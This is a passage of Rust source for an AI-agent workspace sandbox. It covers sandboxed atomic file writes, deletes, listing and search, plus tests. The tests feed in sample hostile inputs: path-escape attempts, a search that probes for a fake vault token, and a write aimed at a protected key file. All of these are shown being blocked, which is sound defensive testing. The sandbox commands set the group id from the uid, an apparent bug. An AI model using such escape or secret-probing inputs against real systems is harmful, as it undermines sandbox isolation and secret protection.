                            sym.col_utf16,
                        );
                        json!({
                            "name": sym.name,
                            "kind": sym.kind,
                            "detail": sym.detail,
                            "line": line,
                            "column": column,
                            "end_line": (sym.end_line_0 as usize).saturating_add(1),
                            "container": sym.container,
                        })
                    })
                    .collect();

                (
                    true,
                    json!({
                        "ok": true,
                        "action": "symbols",
                        "path": rel.as_str(),
                        "symbols": syms,
                        "truncated": truncated,
                    }),
                )
            }
        }
        "diagnostics" => {
            let Some(raw_path) = arguments.get("path").and_then(Value::as_str) else {
                return tool_err(
                    "invalid_arguments",
                    "missing required string 'path' for action 'diagnostics'",
                );
            };
            let include_warnings = arguments
                .get("include_warnings")
                .and_then(Value::as_bool)
                .unwrap_or(true);

            let (rel, file_abs, text) =
                match read_lsp_source_file(config, workdir, agent_root, raw_path, secret_paths)
                    .await
                {
                    Ok(t) => t,
                    Err(err) => return err,
                };

            let raw_items = match config
                .lsp_manager()
                .collect_file_diagnostics(config, workdir.as_str(), agent_root, &file_abs, &text)
                .await
            {
                Ok(d) => d,
                Err(err) => return lsp_acquire_err_to_tool_result(err),
            };

            struct FormattedLspDiagnostic {
                line: usize,
                column: usize,
                severity: u8,
                code: Option<String>,
                source: Option<String>,
                message: String,
            }

            let mut filtered: Vec<FormattedLspDiagnostic> = raw_items
                .into_iter()
                .filter(|d| d.severity == 1 || include_warnings)
                .map(|d| {
                    let (line, column) =
                        crate::lsp::utf16_pos_to_1_based(Some(&text), d.line_0, d.col_utf16);
                    FormattedLspDiagnostic {
                        line,
                        column,
                        severity: d.severity,
                        code: d.code,
                        source: d.source,
                        message: d.message,
                    }
                })
                .collect();

            filtered.sort_by(|a, b| {
                (a.line, a.column, a.severity, &a.code, &a.message)
                    .cmp(&(b.line, b.column, b.severity, &b.code, &b.message))
            });
            let truncated = filtered.len() > LSP_MAX_EXPLICIT_DIAGNOSTICS;
            filtered.truncate(LSP_MAX_EXPLICIT_DIAGNOSTICS);

            let diags: Vec<Value> = filtered
                .into_iter()
                .map(|d| {
                    json!({
                        "severity": diagnostic_severity_label(d.severity),
                        "line": d.line,
                        "column": d.column,
                        "code": d.code,
                        "source": d.source,
                        "message": d.message,
                    })
                })
                .collect();

            (
                true,
                json!({
                    "ok": true,
                    "action": "diagnostics",
                    "path": rel.as_str(),
                    "diagnostics": diags,
                    "truncated": truncated,
                }),
            )
        }
        other => tool_err(
            "invalid_arguments",
            format!(
                "unsupported lsp action '{other}'; expected one of: definition, references, hover, symbols, diagnostics"
            ),
        ),
    }
}

async fn write_workspace_file_atomic(
    workspace_identity: SandboxIdentity,
    agent_root: PathBuf,
    rel: WorkspaceRelPath,
    bytes: Vec<u8>,
    overwrite: bool,
) -> Result<(), WorkspaceOpError> {
    match workspace_identity {
        #[cfg(unix)]
        SandboxIdentity::SwitchTo { uid, gid } => {
            run_workspace_sandbox_atomic_write(&agent_root, &rel, &bytes, overwrite, uid, gid).await
        }
        #[cfg(not(unix))]
        SandboxIdentity::SwitchTo { .. } => Err(WorkspaceOpError::Io(
            "SwitchTo workspace sandbox is only supported on Unix".to_string(),
        )),
        SandboxIdentity::Inherit => tokio::task::spawn_blocking(move || {
            write_workspace_file_inherit(&agent_root, &rel, &bytes, overwrite)
        })
        .await
        .map_err(|e| WorkspaceOpError::Io(e.to_string()))?,
    }
}

fn write_workspace_file_inherit(
    agent_root: &Path,
    rel: &WorkspaceRelPath,
    bytes: &[u8],
    overwrite: bool,
) -> Result<(), WorkspaceOpError> {
    if !agent_root.exists() {
        fs::create_dir_all(agent_root).map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
    }
    let root_meta =
        fs::symlink_metadata(agent_root).map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
    if root_meta.file_type().is_symlink() || !root_meta.file_type().is_dir() {
        return Err(WorkspaceOpError::InvalidPath(
            "agent workspace root is not a regular directory".to_string(),
        ));
    }

    let parent_segs = &rel.segments()[..rel.segments().len() - 1];
    let mut cur = agent_root.to_path_buf();
    for seg in parent_segs {
        cur.push(seg);
        match fs::symlink_metadata(&cur) {
            Ok(meta) => {
                if meta.file_type().is_symlink() {
                    return Err(WorkspaceOpError::InvalidPath(
                        "symbolic links cannot be traversed in workspace paths".to_string(),
                    ));
                }
                if !meta.file_type().is_dir() {
                    return Err(WorkspaceOpError::InvalidPath(format!(
                        "path component '{seg}' is not a directory"
                    )));
                }
            }
            Err(err) if err.kind() == std::io::ErrorKind::NotFound => {
                fs::create_dir(&cur).map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt;
                    let _ = fs::set_permissions(&cur, fs::Permissions::from_mode(0o2770));
                }
            }
            Err(err) => return Err(WorkspaceOpError::Io(err.to_string())),
        }
    }

    let target_file = rel.resolve_under(agent_root);
    if let Ok(meta) = fs::symlink_metadata(&target_file) {
        if meta.file_type().is_symlink() {
            return Err(WorkspaceOpError::InvalidPath(
                "cannot overwrite a symbolic link".to_string(),
            ));
        }
        if meta.file_type().is_dir() {
            return Err(WorkspaceOpError::IsADirectory(
                "a directory with that name already exists".to_string(),
            ));
        }
        if !overwrite {
            return Err(WorkspaceOpError::AlreadyExists(
                "file already exists".to_string(),
            ));
        }
    }

    let mut nonce = [0u8; 16];
    getrandom::getrandom(&mut nonce)
        .map_err(|e| WorkspaceOpError::Io(format!("csprng unavailable: {e}")))?;
    let hex_nonce: String = nonce.iter().map(|b| format!("{b:02x}")).collect();
    let tmp_path = cur.join(format!(".krewos-write-{hex_nonce}.tmp"));

    {
        let mut tmp_file = fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&tmp_path)
            .map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
        tmp_file
            .write_all(bytes)
            .and_then(|_| tmp_file.sync_all())
            .map_err(|e| {
                let _ = fs::remove_file(&tmp_path);
                WorkspaceOpError::Io(e.to_string())
            })?;
    }
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt;
        let _ = fs::set_permissions(&tmp_path, fs::Permissions::from_mode(0o660));
    }

    if !overwrite {
        // Hard-link never clobbers an existing target if a concurrent creator won the race.
        match fs::hard_link(&tmp_path, &target_file) {
            Ok(()) => {
                let _ = fs::remove_file(&tmp_path);
                return Ok(());
            }
            Err(err) if err.kind() == std::io::ErrorKind::AlreadyExists => {
                let _ = fs::remove_file(&tmp_path);
                return Err(WorkspaceOpError::AlreadyExists(
                    "file already exists".to_string(),
                ));
            }
            Err(_) => {
                if fs::symlink_metadata(&target_file).is_ok() {
                    let _ = fs::remove_file(&tmp_path);
                    return Err(WorkspaceOpError::AlreadyExists(
                        "file already exists".to_string(),
                    ));
                }
            }
        }
    }

    fs::rename(&tmp_path, &target_file).map_err(|e| {
        let _ = fs::remove_file(&tmp_path);
        WorkspaceOpError::Io(e.to_string())
    })
}

#[cfg(unix)]
async fn run_workspace_sandbox_atomic_write(
    agent_root: &Path,
    rel: &WorkspaceRelPath,
    bytes: &[u8],
    overwrite: bool,
    uid: crate::shell_exec::SandboxUid,
    gid: crate::shell_exec::SandboxGid,
) -> Result<(), WorkspaceOpError> {
    use std::process::Stdio;
    use tokio::io::AsyncWriteExt;

    crate::shell_exec::ensure_runtime_in_workspace_group(gid);
    let root_for_provision = agent_root.to_path_buf();
    tokio::task::spawn_blocking(move || {
        crate::shell_exec::ensure_workspace_target_dir_sync(
            &root_for_provision,
            SandboxIdentity::SwitchTo { uid, gid },
        )
    })
    .await
    .map_err(|e| WorkspaceOpError::Io(e.to_string()))?
    .map_err(|e| WorkspaceOpError::Io(e.to_string()))?;

    let mut args = Vec::with_capacity(5 + rel.segments().len());
    args.push("-c".to_string());
    args.push(SCRIPT_ATOMIC_WRITE_FILE.to_string());
    args.push(WORKSPACE_WRITE_ARGV0.to_string());
    args.push(agent_root.to_string_lossy().into_owned());
    args.push(if overwrite { "1" } else { "0" }.to_string());
    for seg in rel.segments() {
        args.push(seg.clone());
    }

    let mut command = tokio::process::Command::new(BASH_PROGRAM);
    command
        .args(&args)
        .env_clear()
        .env("PATH", WORKSPACE_WRITE_PATH)
        .current_dir("/")
        .stdin(Stdio::piped())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .kill_on_drop(true)
        .process_group(0)
        .gid(uid.get())
        .uid(uid.get());

    let mut child = command
        .spawn()
        .map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
    if let Some(mut stdin) = child.stdin.take() {
        // Ignore broken pipe here so the child's exit code (e.g. 3/7/8) can be classified below.
        let _ = stdin.write_all(bytes).await;
        let _ = stdin.shutdown().await;
    }

    let output = tokio::time::timeout(WORKSPACE_SANDBOX_OP_TIMEOUT, child.wait_with_output())
        .await
        .map_err(|_| WorkspaceOpError::Io("workspace sandbox write timed out".to_string()))?
        .map_err(|e| WorkspaceOpError::Io(e.to_string()))?;

    if output.status.success() {
        return Ok(());
    }
    match output.status.code() {
        Some(3) => Err(WorkspaceOpError::InvalidPath(
            "symbolic links or non-directory ancestors are forbidden in workspace paths"
                .to_string(),
        )),
        Some(7) => Err(WorkspaceOpError::IsADirectory(
            "a directory with that name already exists".to_string(),
        )),
        Some(8) => Err(WorkspaceOpError::AlreadyExists(
            "file already exists".to_string(),
        )),
        _ => {
            let stderr = String::from_utf8_lossy(&output.stderr);
            let detail = stderr.trim();
            Err(WorkspaceOpError::Io(if detail.is_empty() {
                format!("workspace atomic write exited with {}", output.status)
            } else {
                format!("workspace atomic write failed: {detail}")
            }))
        }
    }
}

async fn unlink_workspace_created_file_atomic(
    workspace_identity: SandboxIdentity,
    agent_root: PathBuf,
    rel: WorkspaceRelPath,
) -> Result<(), WorkspaceOpError> {
    match workspace_identity {
        #[cfg(unix)]
        SandboxIdentity::SwitchTo { uid, gid } => {
            run_workspace_sandbox_atomic_unlink(&agent_root, &rel, uid, gid).await
        }
        #[cfg(not(unix))]
        SandboxIdentity::SwitchTo { .. } => Err(WorkspaceOpError::Io(
            "SwitchTo workspace sandbox is only supported on Unix".to_string(),
        )),
        SandboxIdentity::Inherit => tokio::task::spawn_blocking(move || {
            unlink_workspace_created_file_inherit(&agent_root, &rel)
        })
        .await
        .map_err(|e| WorkspaceOpError::Io(e.to_string()))?,
    }
}

fn unlink_workspace_created_file_inherit(
    agent_root: &Path,
    rel: &WorkspaceRelPath,
) -> Result<(), WorkspaceOpError> {
    let root_meta =
        fs::symlink_metadata(agent_root).map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
    if root_meta.file_type().is_symlink() || !root_meta.file_type().is_dir() {
        return Err(WorkspaceOpError::InvalidPath(
            "agent workspace root is not a regular directory".to_string(),
        ));
    }
    let parent_segs = &rel.segments()[..rel.segments().len() - 1];
    let mut cur = agent_root.to_path_buf();
    for seg in parent_segs {
        cur.push(seg);
        let meta = fs::symlink_metadata(&cur).map_err(|e| WorkspaceOpError::Io(e.to_string()))?;
        if meta.file_type().is_symlink() || !meta.file_type().is_dir() {
            return Err(WorkspaceOpError::InvalidPath(
                "symbolic links or non-directory ancestors are forbidden in workspace paths"
                    .to_string(),
            ));
        }
    }
    let target_file = rel.resolve_under(agent_root);
    match fs::symlink_metadata(&target_file) {
        Ok(meta) => {
            if meta.file_type().is_symlink() || !meta.file_type().is_file() {
                return Err(WorkspaceOpError::InvalidPath(
                    "rollback unlink target is not a regular file".to_string(),
                ));
            }
            fs::remove_file(&target_file).map_err(|e| WorkspaceOpError::Io(e.to_string()))
        }
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(()),
        Err(err) => Err(WorkspaceOpError::Io(err.to_string())),
    }
}

#[cfg(unix)]
async fn run_workspace_sandbox_atomic_unlink(
    agent_root: &Path,
    rel: &WorkspaceRelPath,
    uid: crate::shell_exec::SandboxUid,
    gid: crate::shell_exec::SandboxGid,
) -> Result<(), WorkspaceOpError> {
    use std::process::Stdio;

    crate::shell_exec::ensure_runtime_in_workspace_group(gid);

    let mut args = Vec::with_capacity(4 + rel.segments().len());
    args.push("-c".to_string());
    args.push(SCRIPT_ATOMIC_UNLINK_FILE.to_string());
    args.push(WORKSPACE_WRITE_ARGV0.to_string());
    args.push(agent_root.to_string_lossy().into_owned());
    for seg in rel.segments() {
        args.push(seg.clone());
    }

    let mut command = tokio::process::Command::new(BASH_PROGRAM);
    command
        .args(&args)
        .env_clear()
        .env("PATH", WORKSPACE_WRITE_PATH)
        .current_dir("/")
        .stdin(Stdio::null())
        .stdout(Stdio::null())
        .stderr(Stdio::piped())
        .kill_on_drop(true)
        .process_group(0)
        .gid(uid.get())
        .uid(uid.get());

    let child = command
        .spawn()
        .map_err(|e| WorkspaceOpError::Io(e.to_string()))?;

    let output = tokio::time::timeout(WORKSPACE_SANDBOX_OP_TIMEOUT, child.wait_with_output())
        .await
        .map_err(|_| WorkspaceOpError::Io("workspace sandbox unlink timed out".to_string()))?
        .map_err(|e| WorkspaceOpError::Io(e.to_string()))?;

    if output.status.success() {
        return Ok(());
    }
    match output.status.code() {
        Some(3) => Err(WorkspaceOpError::InvalidPath(
            "symbolic links or non-regular targets are forbidden in workspace rollback".to_string(),
        )),
        _ => {
            let stderr = String::from_utf8_lossy(&output.stderr);
            let detail = stderr.trim();
            Err(WorkspaceOpError::Io(if detail.is_empty() {
                format!("workspace atomic unlink exited with {}", output.status)
            } else {
                format!("workspace atomic unlink failed: {detail}")
            }))
        }
    }
}

#[cfg(unix)]
#[derive(Debug, Clone)]
struct SandboxDirEntry {
    name: String,
    kind: &'static str,
    size: u64,
    modified_at: Option<String>,
}

#[cfg(unix)]
struct SandboxListStackFrame {
    is_dir: bool,
    name: String,
    segments: Vec<String>,
    depth: usize,
    entry_json: ToolListEntry,
}

#[cfg(unix)]
struct SandboxSearchStackFrame {
    is_dir: bool,
    name: String,
    segments: Vec<String>,
    rel_str: String,
    depth: usize,
}

#[cfg(unix)]
async fn run_workspace_sandbox_list_dir(
    agent_root: &Path,
    segments: &[String],
    uid: Option<crate::shell_exec::SandboxUid>,
) -> Result<Vec<SandboxDirEntry>, WorkspaceOpError> {
    use std::process::Stdio;
    use tokio::io::AsyncReadExt;

    let mut args = Vec::with_capacity(4 + segments.len());
    args.push("-c".to_string());
    args.push(SCRIPT_LIST_DIR.to_string());
    args.push("krewos_workspace_list_dir".to_string());
    args.push(agent_root.to_string_lossy().into_owned());
    for seg in segments {
        args.push(seg.clone());
    }

    let mut command = tokio::process::Command::new(BASH_PROGRAM);
    command
        .args(&args)
        .env_clear()
        .env("PATH", WORKSPACE_WRITE_PATH)
        .current_dir("/")
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .kill_on_drop(true)
        .process_group(0);
    if let Some(u) = uid {
        command.gid(u.get()).uid(u.get());
    }

    let mut child = command
        .spawn()
        .map_err(|err| WorkspaceOpError::Io(err.to_string()))?;
    let stdout = child.stdout.take();
    let stderr = child.stderr.take();

    let io_fut = async {
        let mut raw_out = Vec::new();
        let mut raw_err = Vec::new();
        let out_fut = async {
            if let Some(out) = stdout {
                out.take(WORKSPACE_LIST_DIR_MAX_STDOUT_BYTES as u64)
                    .read_to_end(&mut raw_out)
                    .await
            } else {
                Ok(0)
            }
        };
        let err_fut = async {
            if let Some(err) = stderr {
                err.take(4096).read_to_end(&mut raw_err).await
            } else {
                Ok(0)
            }
        };
        let (out_res, err_res, wait_res) = tokio::join!(out_fut, err_fut, child.wait());
        out_res.map_err(|err| WorkspaceOpError::Io(err.to_string()))?;
        let _ = err_res;
        let status = wait_res.map_err(|err| WorkspaceOpError::Io(err.to_string()))?;
        Ok::<(std::process::ExitStatus, Vec<u8>, Vec<u8>), WorkspaceOpError>((
            status, raw_out, raw_err,
        ))
    };

    let (status, raw_out, raw_err) = tokio::time::timeout(WORKSPACE_SANDBOX_OP_TIMEOUT, io_fut)
        .await
        .map_err(|_| WorkspaceOpError::Io("workspace directory read timed out".to_string()))??;

    if status.success() {
        let mut out = Vec::new();
        for rec in raw_out.split(|&b| b == 0) {
            if rec.is_empty() {
                continue;
            }
            let Ok(rec_str) = std::str::from_utf8(rec) else {
                continue;
            };
            let mut parts = rec_str.splitn(4, '\t');
            let (Some(kind_raw), Some(sz_raw), Some(mt_raw), Some(name_raw)) =
                (parts.next(), parts.next(), parts.next(), parts.next())
            else {
                continue;
            };
            if name_raw.is_empty()
                || name_raw == "."
                || name_raw == ".."
                || is_internal_temp_name(name_raw)
                || name_raw
                    .chars()
                    .any(|c| c == '/' || c == '\\' || c.is_control())
            {
                continue;
            }
            let kind = match kind_raw {
                "dir" => "dir",
                "file" => "file",
                "symlink" => "symlink",
                _ => continue,
            };
            let size = sz_raw.trim().parse::<u64>().unwrap_or(0);
            let mt_trimmed = mt_raw.trim();
            let modified_at = (!mt_trimmed.is_empty()).then(|| mt_trimmed.to_string());
            out.push(SandboxDirEntry {
                name: name_raw.to_string(),
                kind,
                size,
                modified_at,
            });
        }
        return Ok(out);
    }

    match status.code() {
        Some(3) => Err(WorkspaceOpError::InvalidPath(
            "target path is not a directory".to_string(),
        )),
        Some(4) => Err(WorkspaceOpError::NotFound(
            "directory not found".to_string(),
        )),
        _ => {
            let stderr_text = String::from_utf8_lossy(&raw_err);
            let detail = stderr_text.trim();
            Err(WorkspaceOpError::Io(if detail.is_empty() {
                format!("workspace directory read exited with {status}")
            } else {
                format!("workspace directory read failed: {detail}")
            }))
        }
    }
}

#[cfg(unix)]
fn prepare_sandbox_list_level(
    items: Vec<SandboxDirEntry>,
    dir_segments: &[String],
    dir_rel_path: &str,
    depth: usize,
    include_hidden: bool,
) -> Vec<SandboxListStackFrame> {
    let mut frames = Vec::new();
    for item in items {
        if !include_hidden && item.name.starts_with('.') {
            continue;
        }
        let is_dir = item.kind == "dir";
        let rel_path = if dir_rel_path.is_empty() {
            item.name.clone()
        } else {
            format!("{dir_rel_path}/{}", item.name)
        };
        let mut segs = Vec::with_capacity(dir_segments.len() + 1);
        segs.extend_from_slice(dir_segments);
        segs.push(item.name.clone());
        frames.push(SandboxListStackFrame {
            is_dir,
            name: item.name,
            segments: segs,
            depth,
            entry_json: ToolListEntry {
                path: rel_path,
                kind: item.kind,
                size: item.size,
                modified_at: item.modified_at,
            },
        });
    }
    frames.sort_by(|a, b| {
        b.is_dir
            .cmp(&a.is_dir)
            .then_with(|| {
                a.name
                    .to_ascii_lowercase()
                    .cmp(&b.name.to_ascii_lowercase())
            })
            .then_with(|| a.name.cmp(&b.name))
    });
    frames
}

#[cfg(unix)]
async fn collect_list_entries_via_sandbox(
    agent_root: &Path,
    rel: &WorkspaceRelPath,
    max_depth: usize,
    include_hidden: bool,
    skip_noisy: bool,
    uid: Option<crate::shell_exec::SandboxUid>,
) -> Result<(Vec<ToolListEntry>, bool), WorkspaceOpError> {
    let root_items = run_workspace_sandbox_list_dir(agent_root, rel.segments(), uid).await?;
    if max_depth == 0 {
        return Ok((Vec::new(), false));
    }

    let mut entries = Vec::new();
    let mut truncated = false;
    let initial =
        prepare_sandbox_list_level(root_items, rel.segments(), rel.as_str(), 1, include_hidden);
    let mut stack: Vec<SandboxListStackFrame> = initial.into_iter().rev().collect();

    while let Some(frame) = stack.pop() {
        if entries.len() >= LIST_FILES_MAX_ENTRIES {
            truncated = true;
            break;
        }
        let sub_rel = frame.entry_json.path.clone();
        entries.push(frame.entry_json);
        if frame.is_dir
            && frame.depth < max_depth
            && !is_ignored_recursive_dir(&frame.name, skip_noisy)
            && let Ok(sub_items) =
                run_workspace_sandbox_list_dir(agent_root, &frame.segments, uid).await
        {
            let sub_frames = prepare_sandbox_list_level(
                sub_items,
                &frame.segments,
                &sub_rel,
                frame.depth + 1,
                include_hidden,
            );
            for sf in sub_frames.into_iter().rev() {
                stack.push(sf);
            }
        }
    }

    Ok((entries, truncated))
}

#[cfg(unix)]
fn prepare_sandbox_search_level(
    items: Vec<SandboxDirEntry>,
    dir_segments: &[String],
    dir_rel_path: &str,
    child_depth: usize,
    skip_noisy: bool,
) -> Vec<SandboxSearchStackFrame> {
    let mut frames = Vec::new();
    for item in items {
        let is_dir = match item.kind {
            "dir" => {
                if is_ignored_recursive_dir(&item.name, skip_noisy) {
                    continue;
                }
                true
            }
            "file" => {
                if item.size > WORKSPACE_TEXT_MAX_BYTES as u64 {
                    continue;
                }
                false
            }
            _ => continue,
        };
        let rel_str = if dir_rel_path.is_empty() {
            item.name.clone()
        } else {
            format!("{dir_rel_path}/{}", item.name)
        };
        let mut segs = Vec::with_capacity(dir_segments.len() + 1);
        segs.extend_from_slice(dir_segments);
        segs.push(item.name.clone());
        frames.push(SandboxSearchStackFrame {
            is_dir,
            name: item.name,
            segments: segs,
            rel_str,
            depth: child_depth,
        });
    }
    frames.sort_by(|a, b| {
        a.name
            .to_ascii_lowercase()
            .cmp(&b.name.to_ascii_lowercase())
            .then_with(|| a.name.cmp(&b.name))
    });
    frames
}

#[cfg(unix)]
async fn collect_searchable_files_via_sandbox(
    agent_root: &Path,
    rel: &WorkspaceRelPath,
    skip_noisy: bool,
    secret_paths: &BTreeSet<String>,
    glob_filter: Option<&CompiledGlob>,
    uid: Option<crate::shell_exec::SandboxUid>,
) -> Result<(Vec<WorkspaceRelPath>, bool), WorkspaceOpError> {
    let root_items = run_workspace_sandbox_list_dir(agent_root, rel.segments(), uid).await?;
    let start_depth = rel.segments().len();
    if start_depth >= WORKSPACE_MAX_DEPTH {
        return Ok((Vec::new(), false));
    }

    let initial = prepare_sandbox_search_level(
        root_items,
        rel.segments(),
        rel.as_str(),
        start_depth + 1,
        skip_noisy,
    );
    let mut stack: Vec<SandboxSearchStackFrame> = initial.into_iter().rev().collect();
    let mut out = Vec::new();
    let mut visited_entries = 0usize;
    let mut scan_limit_hit = false;

    while let Some(frame) = stack.pop() {
        visited_entries += 1;
        if visited_entries > SEARCH_MAX_VISITED_ENTRIES {
            scan_limit_hit = true;
            break;
        }
        if frame.is_dir {
            if frame.depth < WORKSPACE_MAX_DEPTH
                && let Ok(sub_items) =
                    run_workspace_sandbox_list_dir(agent_root, &frame.segments, uid).await
            {
                let sub_frames = prepare_sandbox_search_level(
                    sub_items,
                    &frame.segments,
                    &frame.rel_str,
                    frame.depth + 1,
                    skip_noisy,
                );
                for sf in sub_frames.into_iter().rev() {
                    stack.push(sf);
                }
            }
        } else {
            if secret_paths.contains(&frame.rel_str) {
                continue;
            }
            if let Some(gf) = glob_filter
                && !gf.is_match(&frame.rel_str)
            {
                continue;
            }
            if out.len() >= SEARCH_MAX_SCANNED_FILES {
                scan_limit_hit = true;
                break;
            }
            if let Ok(parsed) = WorkspaceRelPath::parse(&frame.rel_str) {
                out.push(parsed);
            }
        }
    }

    Ok((out, scan_limit_hit))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn temp_ws(tag: &str) -> PathBuf {
        let mut nonce = [0u8; 8];
        getrandom::getrandom(&mut nonce).expect("rng");
        let hex: String = nonce.iter().map(|b| format!("{b:02x}")).collect();
        let dir = std::env::temp_dir().join(format!("krewos-ws-tools-{tag}-{hex}"));
        fs::create_dir_all(&dir).expect("temp ws");
        dir
    }

    #[test]
    fn normalize_agent_workspace_path_strips_self_prefixes_and_blocks_escapes() {
        let ws = Path::new("/tmp/krewos-ws");
        assert_eq!(
            normalize_agent_workspace_path(
                "/workspace/helios/.agents/skills/deploy/SKILL.md",
                ws,
                "helios",
                false
            )
            .expect("default prefix")
            .as_str(),
            ".agents/skills/deploy/SKILL.md"
        );
        assert_eq!(
            normalize_agent_workspace_path(
                "/tmp/krewos-ws/helios/docs/plan.md",
                ws,
                "helios",
                false
            )
            .expect("actual prefix")
            .as_str(),
            "docs/plan.md"
        );
        assert_eq!(
            normalize_agent_workspace_path("~/notes/todo.txt", ws, "helios", false)
                .expect("tilde")
                .as_str(),
            "notes/todo.txt"
        );
        assert_eq!(
            normalize_agent_workspace_path("./src/lib.rs", ws, "helios", false)
                .expect("dot slash")
                .as_str(),
            "src/lib.rs"
        );
        assert!(
            normalize_agent_workspace_path("/workspace/other/secret.txt", ws, "helios", false)
                .is_err()
        );
        assert!(normalize_agent_workspace_path("../escape.txt", ws, "helios", false).is_err());
    }

    #[tokio::test]
    async fn full_lifecycle_write_list_search_read_edit_and_vault_skill_guards() {
        let ws = temp_ws("lifecycle");
        let cfg = ShellExecConfig::new(SandboxIdentity::Inherit, &ws);
        let secrets = vec![
            ResolvedVaultSecret {
                scope: crate::vault::VaultScope::Agent("helios".into()),
                name: "API_TOKEN".into(),
                label: "API Token".into(),
                value: "sk-super-secret-value-12345".into(),
                target_path: None,
            },
            ResolvedVaultSecret {
                scope: crate::vault::VaultScope::Agent("helios".into()),
                name: "SERVICE_KEY_FILE".into(),
                label: "Service Key".into(),
                value: "private-pem-material".into(),
                target_path: Some(".secrets/key.pem".into()),
            },
        ];
        let redactor = VaultRedactor::new(&secrets);

        // 1. Create a nested file with `write_file`.
        let (ok, write_res) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "docs/guide.md",
                "content": "# Guide\n\nToken = sk-super-secret-value-12345\n    steps:\n      - init\n"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok, "write_file failed: {write_res}");
        assert_eq!(write_res["mutated"], json!(true));
        let rev1 = write_res["rev"].as_str().expect("rev1").to_string();

        // 2. `write_file` without `overwrite: true` refuses to clobber.
        let (ok_dup, dup_res) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "docs/guide.md",
                "content": "clobbered"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_dup);
        assert_eq!(dup_res["error"], json!("already_exists"));

        // 3. `read_file` returns numbered lines with Vault secret scrubbed!
        let (ok_read, read_res) = execute_workspace_tool(
            READ_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "path": "/workspace/helios/docs/guide.md" }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_read);
        let content_shown = read_res["content"].as_str().expect("content");
        assert!(content_shown.contains("[REDACTED:API_TOKEN]"));
        assert!(!content_shown.contains("sk-super-secret-value-12345"));

        // 4. Attempting to clobber the file with literal `[REDACTED:API_TOKEN]` is blocked!
        let (ok_clobber, clobber_res) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "docs/guide.md",
                "old_text": "# Guide",
                "new_text": "# Guide [REDACTED:API_TOKEN]"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_clobber);
        assert_eq!(
            clobber_res["error"],
            json!("redacted_placeholder_forbidden")
        );

        // 5. `edit_file` with mis-indented block (Tier 3 `reindented`) + `expected_rev` succeeds!
        let (ok_edit, edit_res) = execute_workspace_tool(
            EDIT_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": "docs/guide.md",
                "expected_rev": rev1,
                "old_text": "steps:\n  - init",
                "new_text": "steps:\n  - init\n  - verify"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_edit, "edit_file failed: {edit_res}");
        assert_eq!(edit_res["match_tiers"], json!(["reindented"]));
        assert!(
            edit_res["snippet"]
                .as_str()
                .expect("snippet")
                .contains("      - verify")
        );

        // 6. `search_files` finds `"verify"`, scrubs secrets, and never leaks via secret oracle!
        let (ok_search, search_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "verify" }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_search);
        assert_eq!(search_res["matches"][0]["path"], json!("docs/guide.md"));
        assert_eq!(search_res["matches"][0]["line"], json!(6));

        let (_, oracle_res) = execute_workspace_tool(
            SEARCH_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "query": "sk-super-secret-value" }),
            &secrets,
            &redactor,
        )
        .await;
        assert_eq!(oracle_res["matches"], json!([]));

        // 7. Vault `secret_paths` cannot be overwritten.
        let (ok_sec, sec_res) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "path": ".secrets/key.pem", "content": "hack", "overwrite": true }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_sec);
        assert_eq!(sec_res["error"], json!("secret_file_protected"));

        // 8. `.agents/skills/<slug>/SKILL.md` rejects malformed frontmatter and accepts valid SKILL.md.
        let (ok_bad_skill, bad_skill_res) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": ".agents/skills/deploy/SKILL.md",
                "content": "# Missing frontmatter\n"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(!ok_bad_skill);
        assert_eq!(bad_skill_res["error"], json!("invalid_skill_markdown"));

        let (ok_good_skill, _) = execute_workspace_tool(
            WRITE_FILE_TOOL_NAME,
            &cfg,
            "helios",
            &json!({
                "path": ".agents/skills/deploy/SKILL.md",
                "content": "---\nname: deploy\ndescription: Deploy checklist\n---\n\nRun checks.\n"
            }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_good_skill);

        // 9. `list_files(recursive: true)` sees both `docs/guide.md` and `.agents/skills/deploy/SKILL.md`.
        let (ok_list, list_res) = execute_workspace_tool(
            LIST_FILES_TOOL_NAME,
            &cfg,
            "helios",
            &json!({ "recursive": true, "max_depth": 5 }),
            &secrets,
            &redactor,
        )
        .await;
        assert!(ok_list);
        let paths: Vec<&str> = list_res["entries"]
            .as_array()
            .expect("entries")
            .iter()
            .filter_map(|e| e["path"].as_str())
            .collect();
        assert!(paths.contains(&"docs/guide.md"));
        assert!(paths.contains(&".agents/skills/deploy/SKILL.md"));

        let _ = fs::remove_dir_all(&ws);
    }

    #[tokio::test]
    async fn write_file_overwrite_preserves_bom_on_lf_and_crlf_files() {
